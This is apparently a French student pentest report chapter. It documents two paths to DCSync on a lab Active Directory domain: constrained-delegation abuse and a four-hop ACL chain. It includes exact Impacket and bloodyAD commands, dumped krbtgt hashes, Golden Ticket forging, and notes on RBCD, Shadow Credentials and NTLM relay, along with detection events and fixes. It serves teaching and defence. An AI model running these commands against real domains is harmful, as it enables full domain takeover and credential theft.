# Chapitre 6 — Élévation jusqu'au DCSync

Ce chapitre couvre **deux chemins indépendants** menant au même résultat : la
réplication des secrets du domaine.

| | Chemin | Primitive abusée | État |
|---|---|---|---|
| **A** | `svc_web` → S4U2Proxy → `Administrator` → DCSync | délégation contrainte Kerberos | ✅ **démontré** |
| **B** | `l.fontaine` → `GG_Helpdesk` → `t.dubois` → `GG_IT_Admins` → DCSync | ACL déléguées (4 sauts) | ✅ **démontré** |

Les deux aboutissent au **même condensat `krbtgt`**, obtenu à 18:03 (A) et à
18:20 (B). Validation croisée : le résultat n'est l'artefact d'aucun des deux.

Les traiter séparément n'est pas une redondance : le chemin A est une faiblesse
de **protocole Kerberos**, le chemin B une faiblesse de **gestion des droits**.
Les correctifs n'ont rien de commun, et un domaine peut très bien être corrigé
sur l'un en restant vulnérable sur l'autre. C'est l'argument central du rapport.

---

# Chemin A — Abus de délégation contrainte et DCSync

Menée depuis **KALI01** contre `pfa.local` en état **`20-vulnerable`**, le
2026-12-22 à 17:54 UTC.

**Compte de départ : `svc_web` / `Sunshine1`**, obtenu au chapitre 4 par
Kerberoasting. Chaîne complète depuis l'extérieur du domaine, sans aucun
identifiant fourni :

```
AS-REP Roasting  →  l.fontaine
      ↓
Kerberoasting    →  svc_web
      ↓
S4U2Proxy        →  ticket LDAP au nom d'Administrator
      ↓
DCSync           →  tous les condensats du domaine
```

## Mécanisme

La reconnaissance (étape B7) avait relevé sur `svc_web` :

```
msDS-AllowedToDelegateTo: ldap/DC01.pfa.local, host/DC01.pfa.local,
                          cifs/DC01, cifs/DC01.pfa.local
```

C'est une **délégation contrainte**. L'intention légitime est qu'un serveur web
puisse agir au nom de l'utilisateur connecté pour interroger l'annuaire. Le
défaut tient en deux points :

1. **`svc_web` porte aussi `TRUSTED_TO_AUTH_FOR_DELEGATION`** (bit `0x1000000`),
   ce qui l'autorise à faire du *protocol transition* — demander un ticket au nom
   d'un utilisateur **qui ne s'est jamais authentifié auprès de lui**. C'est
   l'extension S4U2Self, et c'est elle qui transforme la délégation en usurpation.
   Sans ce drapeau, S4U2Self rend un ticket non transférable et le S4U2Proxy qui
   suit échoue : **la réussite observée en `02` est la preuve que le drapeau est
   posé.** Confirmation directe à relever sur DC01 :
   `Get-ADUser svc_web -Properties userAccountControl,msDS-AllowedToDelegateTo | fl`
2. **Kerberos ne vérifie pas le SPN demandé dans le ticket de service.** Le
   contrôleur autorise `ldap/DC01.pfa.local` ; le client peut ensuite présenter
   ce même ticket à `cifs/DC01` ou à n'importe quel autre service du même hôte.
   La « contrainte » porte sur la machine, pas sur le service.

Quiconque connaît le mot de passe de `svc_web` peut donc obtenir un ticket LDAP
valide **au nom de l'administrateur du domaine**, sans jamais connaître le mot de
passe de ce dernier.

## Traçabilité

| Pièce | Commande exacte | Machine | Horodatage |
|---|---|---|---|
| `01-getTGT-svc-web.png` | `getTGT.py pfa.local/svc_web:'Sunshine1' -dc-ip 10.10.10.10 2>&1 \| tee 01-tgt-svcweb.txt` | KALI01 | 17:54 UTC |
| `02-getST-s4u2proxy-administrator.png` | `getST.py -spn ldap/DC01.pfa.local -impersonate Administrator pfa.local/svc_web:'Sunshine1' -dc-ip 10.10.10.10 2>&1 \| tee 02-s4u2proxy.txt` | KALI01 | 17:54 UTC |
| **`03-dcsync-krbtgt.png`** | `export KRB5CCNAME=Administrator@ldap_DC01.pfa.local@PFA.LOCAL.ccache` puis `secretsdump.py -k -no-pass -just-dc-user krbtgt DC01.pfa.local 2>&1 \| tee 03-dcsync-krbtgt.txt` | KALI01 | 18:03 UTC |

Snapshot de départ : **`20-vulnerable`** (`ami-0776ebb2558d996a3`).

## Ce que les deux captures prouvent

`01` — Impacket 0.13.1 obtient un **TGT** pour `svc_web` et l'écrit dans
`svc_web.ccache`. Rien d'anormal : n'importe quel compte valide peut faire cela.
La pièce sert de point de départ daté de la chaîne.

`02` — la sortie énumère les trois échanges Kerberos dans l'ordre :

```
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@ldap_DC01.pfa.local@PFA.LOCAL.ccache
```

**Le point décisif est l'absence d'erreur.** Un domaine correctement configuré
répondrait `KDC_ERR_BADOPTION` à la requête S4U2Proxy. Ici le contrôleur délivre
le ticket : il considère que `svc_web` a le droit d'agir au nom de
l'administrateur auprès de son propre service LDAP.

Le nom du fichier produit est à lui seul la preuve :
`Administrator@ldap_DC01.pfa.local@PFA.LOCAL.ccache`.

## DCSync — la compromission totale du domaine

Capture `03-dcsync-krbtgt.png`. Le ticket du chapitre précédent est présenté au
service LDAP de DC01 via `-k -no-pass` : Impacket ne fournit **aucun mot de
passe**, il se contente du ticket Kerberos trouvé dans `KRB5CCNAME`.

```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:97abbed5707a0d87013cf68c7f616999:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:b08b4cebcd337024d3b55064b2c2de4c21199f835c299e6ee897a8f731028e66
krbtgt:aes128-cts-hmac-sha1-96:aead3600c92b7aca7b5dcac09c0f6642
krbtgt:des-cbc-md5:e63dc8386b5ec4d3
```

### Lecture ligne à ligne

**`Using the DRSUAPI method`** — c'est le point le plus important du chapitre.
Impacket n'exploite aucune faille : il appelle `DRSGetNCChanges`, l'interface de
réplication que les contrôleurs de domaine utilisent entre eux. Du point de vue
de DC01, la requête est **indiscernable d'une réplication légitime**. Il n'y a
ni dépassement de tampon, ni fichier déposé, ni service installé. C'est la raison
pour laquelle le DCSync passe inaperçu sans supervision dédiée.

**`krbtgt:502`** — le RID 502 est celui du compte de service Kerberos du domaine,
le même sur tout domaine Active Directory. Ce compte ne sert jamais à ouvrir une
session : sa seule fonction est de **signer les TGT**.

**`aad3b435b51404eeaad3b435b51404ee`** — ce n'est pas un secret. C'est le
condensat LM de la chaîne vide, affiché à l'identique sur tous les comptes depuis
que LM est désactivé par défaut. Le secret est le champ suivant.

**`97abbed5707a0d87013cf68c7f616999`** — **le condensat NT de `krbtgt`.** Avec
cette valeur, un attaquant forge hors ligne un TGT arbitraire : n'importe quel
nom d'utilisateur, n'importe quels SID de groupes, n'importe quelle durée de vie.
C'est le **Golden Ticket**. Le contrôleur l'acceptera, puisqu'il vérifie la
signature avec cette même clé.

**Les clés AES** sont relevées au passage : elles servent à forger un Golden
Ticket en AES plutôt qu'en RC4, ce qui évite de déclencher les détections qui
s'alarment d'un chiffrement RC4 anormal.

### Portée réelle

La commande a volontairement été limitée à `-just-dc-user krbtgt`, pour que la
preuve reste lisible. **La même commande sans ce filtre rend les condensats de
l'intégralité des comptes du domaine** — les 31 utilisateurs, les comptes
machine, et l'historique des mots de passe.

À ce stade, la question n'est plus « l'attaquant peut-il devenir administrateur »
mais « le domaine peut-il encore être considéré comme fiable ». La réponse est
non : seule la rotation **deux fois** du mot de passe de `krbtgt` invalide les
Golden Tickets déjà forgés, et une reconstruction du domaine reste la seule
réponse réellement sûre.

### Chaîne complète, de bout en bout

| Étape | Point de départ | Obtenu |
|---|---|---|
| AS-REP Roasting | **aucun identifiant** | `l.fontaine:Football1` |
| Kerberoasting | `l.fontaine` | `svc_web:Sunshine1` |
| S4U2Proxy | `svc_web` | ticket LDAP au nom d'`Administrator` |
| DCSync | ce ticket | **`krbtgt` NT + clés AES** |

Quatre étapes, aucune faille logicielle, aucun exploit mémoire, aucun code
malveillant déposé sur une machine. **Uniquement des fonctions documentées de
Kerberos et d'Active Directory, utilisées exactement comme prévu.**

## Reste à faire sur le chemin A

1. la démonstration du **Golden Ticket** à partir du condensat obtenu (tâche 3.9) ;
2. le rapatriement des fichiers `.txt` de KALI01 vers ce dossier.

## Correctifs attendus en phase 4

- **supprimer `msDS-AllowedToDelegateTo` sur `svc_web`** — la délégation n'a
  aucune justification fonctionnelle dans ce laboratoire ;
- si une délégation reste nécessaire, retirer au minimum
  `TRUSTED_TO_AUTH_FOR_DELEGATION` : sans *protocol transition*, l'attaquant ne
  peut usurper qu'un compte qui s'est réellement authentifié auprès du service ;
- placer les comptes sensibles (`Administrator`, les comptes de service à
  privilèges) dans le groupe **`Protected Users`** et cocher
  *Account is sensitive and cannot be delegated* (`NOT_DELEGATED`, bit `0x100000`) :
  le contrôleur refuse alors toute délégation les concernant, quelle que soit la
  configuration du service ;
- remplacer `svc_web` par un **gMSA**, dont le mot de passe n'est jamais connu
  d'un humain et tourne tous les 30 jours — ce qui aurait rompu la chaîne dès le
  Kerberoasting.

---

# Chemin B — Chaîne d'ACL déléguées

**Statut : à exécuter.** Aucune preuve collectée.

C'est le chemin que le sujet désigne explicitement (« élévation de privilèges par
abus d'ACL »), et il est plus représentatif du terrain que le chemin A : il ne
repose sur aucune subtilité de protocole, seulement sur des droits que des
administrateurs ont délégués un jour et jamais retirés.

Posé par `scripts/02-vulnerable/03-acl-dangereuses.ps1`.

## Le chemin principal — quatre sauts, quatre primitives différentes

```
l.fontaine                 (alternant — compte déjà cassé en AS-REP)
    │  GenericAll
    ▼
GG_Helpdesk                (il s'ajoute lui-même au groupe)
    │  ForceChangePassword
    ▼
t.dubois                   (admin réseau — il réinitialise son mot de passe)
    │  WriteDacl
    ▼
GG_IT_Admins               (il s'octroie GenericAll, puis s'ajoute)
    │  DS-Replication-Get-Changes + ...-All
    ▼
objet domaine              (DCSync)
```

Chaque saut utilise une **primitive distincte**, délibérément : le rapport peut
les traiter une par une, et aucune ne se corrige de la même façon.

| Saut | Primitive | GUID / droit | Ce qu'elle permet |
|---|---|---|---|
| 1 | `GenericAll` sur un groupe | contrôle total | s'ajouter soi-même comme membre |
| 2 | `ForceChangePassword` | `00299570-246d-11d0-a768-00aa006e0529` | changer un mot de passe **sans connaître l'ancien** |
| 3 | `WriteDacl` | — | ne donne pas l'accès : donne le droit de **se le donner** |
| 4 | `DS-Replication-Get-Changes` + `-All` | `1131f6aa-…` et `1131f6ad-…` | demander au DC de répliquer n'importe quel secret |

Le saut 4 est le plus réaliste des quatre : un droit de réplication accordé à
l'équipe IT pour un outil de synchronisation d'annuaire, puis jamais retiré.
C'est exactement ainsi que naissent les chemins DCSync en entreprise.

## Deux chemins secondaires

Ils existent pour démontrer qu'**il ne suffit pas de corriger une primitive**.

| Trustee | Droit | Cible | Abus |
|---|---|---|---|
| `GG_IT_Support` | `GenericWrite` | `h.perrin` | écrire un `servicePrincipalName`, Kerberoaster le compte, puis effacer le SPN — presque indétectable a posteriori |
| `a.rousseau` | `WriteOwner` | `GG_Backup_Operators` | devenir propriétaire, donc pouvoir réécrire les ACL — même résultat que `WriteDacl`, par une autre porte |

## Traçabilité

| Pièce | Commande exacte | Machine | Horodatage |
|---|---|---|---|
| `10-bloodyad-writable-1-ws02-rbcd.png` à `-3-...png` | `bloodyAD --host 10.10.10.10 -d pfa.local -u l.fontaine -p 'Football1' get writable --detail 2>&1 \| tee 10-droits-ecriture-fontaine.txt` | KALI01 | 18:07 UTC |
| **`11-bloodyad-writable-synthese.png`** | `grep -n "distinguishedName" ~/10-droits-ecriture-fontaine.txt` | KALI01 | 18:11 UTC |
| `12-saut1-ajout-helpdesk.png` | `bloodyAD ... -u l.fontaine -p 'Football1' add groupMember GG_Helpdesk l.fontaine` | KALI01 | 18:13 UTC |
| **`13-verif-membres-helpdesk.png`** | `bloodyAD ... -u l.fontaine -p 'Football1' get object GG_Helpdesk --attr member` | KALI01 | 18:13 UTC |
| `14-saut2-reset-dubois.png` | `bloodyAD ... -u l.fontaine -p 'Football1' set password t.dubois 'Pfa-Lab-Dubois-2026!'` | KALI01 | 18:15 UTC |
| **`15-verif-auth-dubois.png`** | `nxc ldap 10.10.10.10 -u t.dubois -p 'Pfa-Lab-Dubois-2026!' -d pfa.local` | KALI01 | 18:15 UTC |
| **`16-saut3-writedacl-et-membre-deja-present.png`** | `bloodyAD ... -u t.dubois -p 'Pfa-Lab-Dubois-2026!' add genericAll GG_IT_Admins t.dubois` puis `... add groupMember GG_IT_Admins t.dubois` | KALI01 | 18:17 UTC |
| **`17-saut3-backdoor-dacl-et-ajout-fontaine.png`** | `bloodyAD ... -u t.dubois -p 'Pfa-Lab-Dubois-2026!' add genericAll GG_IT_Admins l.fontaine` puis `... -u l.fontaine -p 'Football1' add groupMember GG_IT_Admins l.fontaine` | KALI01 | 18:19 UTC |
| **`18-saut4-dcsync-fontaine.png`** | `secretsdump.py -just-dc-user krbtgt pfa.local/l.fontaine:'Football1'@10.10.10.10` | KALI01 | 18:20 UTC |
| `20-golden-ticket-forge-et-compte-inexistant.png` | `lookupsid.py ... 0`, `ticketer.py -nthash 97abbed... -domain-sid S-1-5-21-2665691676-3121967543-3179278900 -domain pfa.local fantome`, `bloodyAD ... get object fantome`, `nxc smb DC01.pfa.local -k --use-kcache` | KALI01 | 18:22 UTC |
| **`21-golden-ticket-dcsync-administrator.png`** | `export KRB5CCNAME=fantome.ccache` puis `secretsdump.py -k -no-pass -just-dc-user Administrator DC01.pfa.local` | KALI01 | 18:25 UTC |

> **À partir d'ici, les commandes écrivent dans l'annuaire.** Tout ce qui suit
> modifie `20-vulnerable` de façon permanente : appartenances de groupe, mots de
> passe, descripteurs de sécurité. La restauration se fait en relançant une
> instance depuis `ami-0776ebb2558d996a3` — pas par un retour arrière.
> Voir [lab/06-etats-du-lab.md](../../lab/06-etats-du-lab.md).

`bloodyAD` installé pour l'occasion :
`sudo PIPX_HOME=/opt/pipx PIPX_BIN_DIR=/usr/local/bin pipx install bloodyAD`.
Absent de l'image, qui est une **Ubuntu 24.04** et non une Kali.

## Reconnaissance des droits — ce que `get writable` a révélé

La commande répond à la question de l'attaquant : *sur quoi ai-je le droit
d'écrire ?* Elle est menée avec le seul compte `l.fontaine`, obtenu en AS-REP.

Elle sort trois catégories d'objets, qu'il faut savoir distinguer — c'est tout
l'enjeu de l'analyse.

### 1. Le bruit par défaut, à écarter

`CN=Lucas Fontaine` elle-même et `CN=S-1-5-11,CN=ForeignSecurityPrincipals`
(c'est-à-dire *Authenticated Users*) listent des dizaines d'attributs en
`WRITE` : `telephoneNumber`, `postalCode`, `thumbnailPhoto`, `wWWHomePage`,
les `msDS-cloudExtensionAttribute*`…

**Ce ne sont pas des vulnérabilités.** Ce sont les jeux de propriétés
*Personal Information* et *Web Information* qu'Active Directory accorde à tout
utilisateur sur son propre objet depuis Windows 2000, pour qu'il mette à jour sa
fiche d'annuaire. Les citer comme findings décrédibiliserait le rapport.

### 2. `WS02` — l'écriture du RBCD

```
distinguishedName: CN=WS02,OU=Postes,OU=PFA,DC=pfa,DC=local
msDS-AllowedToActOnBehalfOfOtherIdentity: WRITE
```

**Une seule ligne, et c'est la plus importante des trois captures.**

La reconnaissance (étape B7b) avait conclu que l'attribut RBCD de WS02 était
*absent*. C'était exact, et c'était trompeur : l'attribut n'est pas **écrit**,
mais `l.fontaine` a le droit de **l'écrire**. Or cet attribut dit *« voici qui a
le droit d'agir au nom d'autrui sur cette machine »*. Pouvoir le remplir, c'est
pouvoir s'y inscrire soi-même.

Le droit vient de `GG_IT_Support`, dont `l.fontaine` est membre — posé par
`scripts/02-vulnerable/04-delegation.ps1`. Le scénario d'abus complet :

1. créer un compte machine (`addcomputer.py`) — le quota
   `ms-DS-MachineAccountQuota` vaut 10 par défaut, **tout utilisateur du domaine
   peut le faire** ;
2. inscrire ce compte dans le RBCD de WS02 (`rbcd.py -delegate-to 'WS02$'
   -action write`) ;
3. demander un ticket au nom de n'importe qui sur WS02 (`getST.py -impersonate`).

**C'est le chemin direct vers WS02 pour le mouvement latéral (tâche 3.7)**, sans
jamais connaître un seul mot de passe d'administrateur.

### 3. `h.perrin` — le `GenericWrite`

Captures `-2` et `-3`. `l.fontaine` peut écrire **tous** les attributs de
`CN=Hugo Perrin`. Deux lignes méritent d'être encadrées dans le rapport :

| Attribut | Attaque |
|---|---|
| `servicePrincipalName` | **Kerberoasting ciblé** : on pose un SPN sur le compte, on demande le ticket, on casse hors ligne, on efface le SPN. Presque indétectable a posteriori. |
| `msDS-KeyCredentialLink` | **Shadow Credentials** : on associe une paire de clés dont on détient la privée, puis on s'authentifie en PKINIT **au nom de `h.perrin`** et on récupère son condensat NT. |

`msDS-KeyCredentialLink` est le meilleur des deux, et de loin : il ne change pas
le mot de passe (donc n'alerte pas l'utilisateur), ne dépend d'aucun
dictionnaire (donc réussit toujours), et rend directement le condensat NT.
C'est le chemin à privilégier pour la démonstration.

> **Le script `03-acl-dangereuses.ps1` prévoyait le Kerberoasting ciblé.
> `get writable` en a révélé un meilleur, que personne n'avait planifié.** C'est
> la valeur de l'énumération : elle ne vérifie pas une hypothèse, elle en
> produit.

### 4. La synthèse — `11-bloodyad-writable-synthese.png`

```
grep -n "distinguishedName" ~/10-droits-ecriture-fontaine.txt
```

Sept objets, sur un seul écran. **C'est la capture à mettre dans le rapport** :
la sortie brute fait plus de 500 lignes, illisible pour un jury ; celle-ci se
lit en dix secondes.

| Ligne | Objet | Verdict |
|---|---|---|
| 2 | `CN=S-1-5-11,CN=ForeignSecurityPrincipals` | *Authenticated Users* — défaut, sans impact |
| 6 | `CN=WS02,OU=Postes` | **RBCD — mouvement latéral** |
| 9 | `CN=Lucas Fontaine` | son propre objet — défaut, sans impact |
| 88 | `CN=Hugo Perrin` | **GenericWrite — Shadow Credentials** |
| **409** | **`CN=GG_Helpdesk,OU=Groupes`** | **GenericAll — saut 1 confirmé** |
| 525 | `DC=pfa.local,CN=MicrosoftDNS,DC=DomainDnsZones` | zone DNS intégrée |
| 529 | `DC=_msdcs.pfa.local,...,DC=ForestDnsZones` | zone DNS intégrée |

**`GG_Helpdesk` apparaît en ligne 409**, ce que les trois captures précédentes ne
montraient pas : la sortie défilait au-delà. Le saut 1 de la chaîne est donc
**prouvé**, et les ~116 lignes d'attributs qui suivent (409 → 525) sont la
signature d'un `GenericAll` : tous les attributs de l'objet sont inscriptibles.

#### Les deux zones DNS méritent une nuance

Elles sont inscriptibles **par défaut** : Active Directory accorde `CreateChild`
sur ses zones DNS intégrées à tout utilisateur authentifié, pour que les postes
enregistrent leur propre nom.

Mais contrairement au bruit du point 1, **ce défaut-là est réellement
exploitable** : il permet l'attaque **ADIDNS** — créer un enregistrement
générique `*` ou `wpad` pour détourner le trafic, puis relayer l'authentification
NTLM qui en résulte. Et la reconnaissance (étape A2) a relevé que **WS01 et WS02
n'exigent pas la signature SMB** (`signing:False`), ce qui rend le relais
possible vers ces deux postes.

Contrairement à Responder ou mitm6, cette attaque **n'a besoin ni de diffusion ni
de multidiffusion** : elle n'utilise que du DNS et du SMB. Elle fonctionnerait
donc sur le déploiement AWS, où les deux autres sont inopérantes.

Piste à exploiter en tâche 3.7, hors du chemin principal.

## Saut 1 — `GenericAll` sur `GG_Helpdesk` : exécuté

```
[+] l.fontaine added to GG_Helpdesk
```

Une ligne, aucune erreur, aucun mot de passe d'administrateur. **`GenericAll`
sur un groupe équivaut à l'appartenance à ce groupe** : rien n'empêche le
titulaire du droit de s'inscrire lui-même dans l'attribut `member`.

La vérification (`13-verif-membres-helpdesk.png`) est la pièce qui compte :

```
distinguishedName: CN=GG_Helpdesk,OU=Groupes,OU=PFA,DC=pfa,DC=local
member: CN=Lucas Fontaine,OU=IT,... ; CN=Amelie Rousseau,OU=IT,... ;
        CN=Julien Martin,OU=IT,...
```

`Lucas Fontaine` figure désormais à côté d'`Amelie Rousseau` et de
`Julien Martin`, les deux membres légitimes relevés en reconnaissance. **Rien ne
distingue l'intrus des titulaires.** Un audit des appartenances de groupe ne
verrait qu'un troisième membre, sans anomalie apparente.

### Pourquoi l'appartenance est immédiatement effective

Point souvent mal compris, et qu'un jury peut questionner. L'appartenance à un
groupe est inscrite dans le **PAC du ticket Kerberos** au moment de
l'authentification : un TGT déjà émis ne la connaîtra jamais, et il faudrait en
demander un nouveau.

Ici la question ne se pose pas : `bloodyAD` s'authentifie avec un couple
identifiant / mot de passe à chaque exécution. Le contrôleur reconstruit le
jeton d'accès à chaque connexion, et le nouveau droit s'applique dès la commande
suivante. **Si le saut 2 échouait en `insufficientAccessRights`, le premier
réflexe serait au contraire de purger le cache de tickets** (`kdestroy`) avant
de conclure à un échec de l'attaque.

### Ce que cela laisse comme trace

Une modification de l'attribut `member` génère l'événement **4728**
(*A member was added to a security-enabled global group*) dans le journal de
sécurité du contrôleur. L'attaque n'est donc pas invisible — elle est
**indistincte** : exactement le même événement qu'un ajout légitime par un
administrateur. Sans corrélation avec l'identité de l'auteur et son habilitation
réelle, aucune alerte ne se déclenche. C'est le point à développer en phase 6
(détection).

## Saut 2 — `ForceChangePassword` sur `t.dubois` : exécuté

```
[+] Password changed successfully!
```

Puis la vérification, avec un **outil différent** — c'est délibéré : prouver le
résultat avec l'outil qui l'a produit serait circulaire.

```
LDAP  10.10.10.10  389  DC01  [*] Windows Server 2022 Build 20348 (name:DC01)
                              (domain:pfa.local) (signing:None) (channel binding:No TLS cert)
LDAP  10.10.10.10  389  DC01  [+] pfa.local\t.dubois:Pfa-Lab-Dubois-2026!
```

**L'alternante vient de prendre le contrôle du compte d'un administrateur
réseau, sans avoir jamais connu son mot de passe.**

### La distinction à faire devant le jury

`ForceChangePassword` n'est pas « changer un mot de passe ». C'est le droit
étendu *User-Force-Change-Password* (`00299570-246d-11d0-a768-00aa006e0529`),
qui permet de **réinitialiser** un secret sans fournir l'ancien.

La distinction est fondamentale :

| | Changement | Réinitialisation |
|---|---|---|
| Ancien mot de passe requis | oui | **non** |
| Droit nécessaire | aucun (l'utilisateur lui-même) | `ForceChangePassword` |
| Usage légitime | l'utilisateur fait tourner son secret | un guichet de support dépanne un oubli |

Le droit est parfaitement justifié pour un helpdesk. **Le défaut n'est pas le
droit, c'est son périmètre** : il a été accordé sur le domaine entier au lieu
d'une OU d'utilisateurs finaux, et il couvre donc aussi les comptes
d'administration.

### Un constat d'audit livré par la bannière

La ligne de bannière de `nxc` n'était pas l'objet de la commande, mais elle
contient un finding :

```
(signing:None) (channel binding:No TLS cert)
```

**DC01 n'exige pas la signature LDAP, ni la liaison de canal (channel binding).**
À ne pas confondre avec la signature SMB, relevée en A2 comme `signing:True` sur
DC01 : ce sont deux protocoles et deux réglages distincts. Le contrôleur est
correctement configuré sur l'un et pas sur l'autre.

Conséquence : une authentification NTLM interceptée peut être **relayée vers le
LDAP du contrôleur**, ce qui suffit à écrire un RBCD sur une machine ou à
s'ajouter à un groupe — sans jamais casser le moindre mot de passe. C'est la
brique qui manquait à la piste ADIDNS relevée plus haut.

Correctif : `LDAPServerIntegrity = 2` et `LdapEnforceChannelBinding = 2`,
à poser par GPO en phase 4.

### Bruit laissé

Événement **4724** (*An attempt was made to reset an account's password*) sur
DC01. Comme pour le saut 1, il est indistinct d'un dépannage légitime — sauf
qu'ici la cible est un compte d'administration, ce qui en fait un signal de
détection bien plus exploitable. **Une règle « réinitialisation d'un compte
privilégié par un compte non privilégié » aurait levé une alerte ici**, là où le
saut 1 serait passé inaperçu.

### Effet de bord à assumer

L'ancien mot de passe de `t.dubois` est définitivement perdu. En audit réel,
cette étape est **interdite sans accord écrit préalable** : elle interrompt le
travail du titulaire et peut casser des services s'exécutant sous ce compte.
Un véritable pentest privilégierait ici les *Shadow Credentials* sur `h.perrin`,
qui donnent le même résultat **sans toucher au mot de passe**.

## Saut 3 — `WriteDacl` sur `GG_IT_Admins` : réussi, et révélateur d'un défaut du laboratoire

Capture `16-saut3-writedacl-et-membre-deja-present.png`. Deux commandes, un
succès et une erreur — et l'erreur est la pièce la plus instructive du chapitre.

### 3a — l'écriture du descripteur de sécurité : réussie

```
[+] t.dubois has now GenericAll on GG_IT_Admins
```

C'est la démonstration exacte de ce qu'est `WriteDacl`. Ce droit **ne donne
aucun accès à l'objet** : il donne le droit de réécrire la liste de qui y a
accès. `t.dubois` ne pouvait pas administrer `GG_IT_Admins` ; il vient de
s'octroyer lui-même le `GenericAll` qui le lui permet. Une commande, aucune
élévation préalable, aucune alerte.

C'est la raison pour laquelle `WriteDacl` et `WriteOwner` sont classés aussi
haut que `GenericAll` dans BloodHound : **ils y mènent en une étape.**

### 3b — l'ajout au groupe : refusé, pour une raison inattendue

```
badldap.commons.exceptions.LDAPModifyException: entryAlreadyExists
Reason: (ERROR_MEMBER_IN_ALIAS)
The specified account name is already a member of the group.
```

**Ce n'est pas un échec de l'attaque.** Le contrôleur refuse d'ajouter
`t.dubois` à `GG_IT_Admins` parce qu'il **y est déjà**.

Vérification dans le code de construction de l'annuaire —
`scripts/01-build-ad.ps1`, ligne 153 :

```powershell
Add-LabGroupMember -Group 'GG_IT_Admins' -Members @('c.bernard','t.dubois')
```

`t.dubois` est administrateur réseau : son appartenance à `GG_IT_Admins` est
posée dès la construction de l'annuaire sain. Or
`scripts/02-vulnerable/03-acl-dangereuses.ps1` lui accorde ensuite `WriteDacl`
sur ce même groupe.

### Conséquence pour l'analyse — à assumer dans le rapport

**Le saut 3 de la chaîne telle qu'elle a été conçue est structurellement
redondant.** Compromettre `t.dubois` donne immédiatement `GG_IT_Admins`, donc
immédiatement le DCSync : le `WriteDacl` n'apporte aucun privilège
supplémentaire sur ce chemin précis.

C'est un défaut de conception du laboratoire, trouvé **par l'exécution de
l'attaque elle-même** — exactement comme l'absence de `g.renard` dans
`GG_Commercial` l'avait été par la reconnaissance. Le dissimuler serait une
faute ; le documenter est au contraire un argument : *un chemin d'attaque réel
comporte souvent des raccourcis que le modèle théorique ignore, et l'outillage
les révèle*.

Trois réponses possibles, par ordre de coût :

| Réponse | Coût | Effet |
|---|---|---|
| Documenter et poursuivre | nul | la chaîne atteint quand même le DCSync ; le `WriteDacl` reste prouvé par 3a |
| Démontrer le `WriteDacl` sur un **autre bénéficiaire** | une commande | restaure tout l'intérêt du saut, et illustre une technique de persistance réelle |
| Retirer `t.dubois` de `GG_IT_Admins` dans `01-build-ad.ps1` | reconstruction de l'annuaire + nouvelle AMI | chaîne à 4 sauts authentiques |

**Retenu : la deuxième.** Plutôt que de s'ajouter lui-même, `t.dubois` accorde
le `GenericAll` à `l.fontaine`, qui s'ajoute ensuite au groupe avec son propre
compte. Le saut redevient démonstratif, et il illustre ce qu'un attaquant fait
réellement d'un `WriteDacl` : **il backdoore le descripteur de sécurité d'un
groupe privilégié au profit d'un compte qu'il contrôle**, pour conserver l'accès
même si le compte administrateur compromis est réinitialisé.

### 3b bis — le contournement : exécuté

Capture `17-saut3-backdoor-dacl-et-ajout-fontaine.png`.

```
[+] l.fontaine has now GenericAll on GG_IT_Admins      ← commande lancée en t.dubois
[+] l.fontaine added to GG_IT_Admins                   ← commande lancée en l.fontaine
```

Les deux lignes ne sont pas équivalentes, et c'est tout l'intérêt de les avoir
capturées ensemble : **la première est exécutée sous l'identité de `t.dubois`,
la seconde sous celle de `l.fontaine`**. Le changement d'identité entre les deux
commandes est lisible dans la capture elle-même.

Ce que cela prouve, et que le saut 3a seul ne prouvait pas : `WriteDacl` permet
d'accorder un accès **à n'importe quel principal**, pas seulement à soi-même.
C'est ce qui en fait une primitive de **persistance** autant que d'élévation. Si
l'équipe de sécurité détecte la compromission de `t.dubois` et réinitialise son
mot de passe, l'attaquant conserve son accès : l'ACE posée au profit de
`l.fontaine` survit, et elle ne figure dans aucun tableau de bord
d'appartenances de groupe — seul un audit du descripteur de sécurité la verrait.

**`l.fontaine`, alternante, est désormais membre de `GG_IT_Admins`**, groupe
porteur des droits `DS-Replication-Get-Changes` et `-All` sur l'objet domaine.
Le saut 4 est à portée.

## Saut 4 — `DS-Replication-Get-Changes` : la chaîne aboutit

Capture `18-saut4-dcsync-fontaine.png`.

```
secretsdump.py -just-dc-user krbtgt pfa.local/l.fontaine:'Football1'@10.10.10.10

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:97abbed5707a0d87013cf68c7f616999:::
[*] Kerberos keys grabbed
```

**Aucun ticket, aucun artifice : le compte de l'alternante et son mot de passe.**
`GG_IT_Admins` porte les droits de réplication sur l'objet domaine, et
`l.fontaine` en est membre depuis le saut 3. Le contrôleur lui répond donc comme
il répondrait à un autre contrôleur.

### Le détail qui vaut la démonstration

Le condensat obtenu — `97abbed5707a0d87013cf68c7f616999` — est **identique, au
caractère près, à celui du chemin A** (capture `03-dcsync-krbtgt.png`,
18:03 UTC).

Ce n'est pas une redite, c'est une **validation croisée**. Deux chemins
techniquement sans rapport :

- le chemin A exploite une faiblesse du **protocole Kerberos** (délégation
  contrainte avec transition de protocole) ;
- le chemin B exploite une faiblesse de **gestion des droits** (quatre ACE
  déléguées à tort).

Ils convergent sur le même secret. Cela prouve que le résultat n'est l'artefact
ni de l'un ni de l'autre, et surtout : **corriger un seul des deux chemins ne
protège pas le domaine.** C'est l'argument central à défendre devant le jury, et
il ne tient que parce que les deux ont été joués.

### La chaîne complète du chemin B

| Saut | Identité utilisée | Primitive | Obtenu |
|---|---|---|---|
| 0 | *aucune* | AS-REP Roasting | `l.fontaine:Football1` |
| 1 | `l.fontaine` | `GenericAll` | appartenance à `GG_Helpdesk` |
| 2 | `l.fontaine` (via Helpdesk) | `ForceChangePassword` | contrôle de `t.dubois` |
| 3 | `t.dubois` puis `l.fontaine` | `WriteDacl` | appartenance à `GG_IT_Admins` |
| 4 | `l.fontaine` | `DS-Replication-Get-Changes` | **secrets du domaine** |

Cinq commandes utiles. **Aucune faille logicielle, aucun exploit, aucun code
déposé sur une machine.** Uniquement des droits accordés à tort et des fonctions
documentées d'Active Directory, utilisées exactement comme prévu.

Un mot de passe présent dans `rockyou.txt` — un dictionnaire public de 2009 —
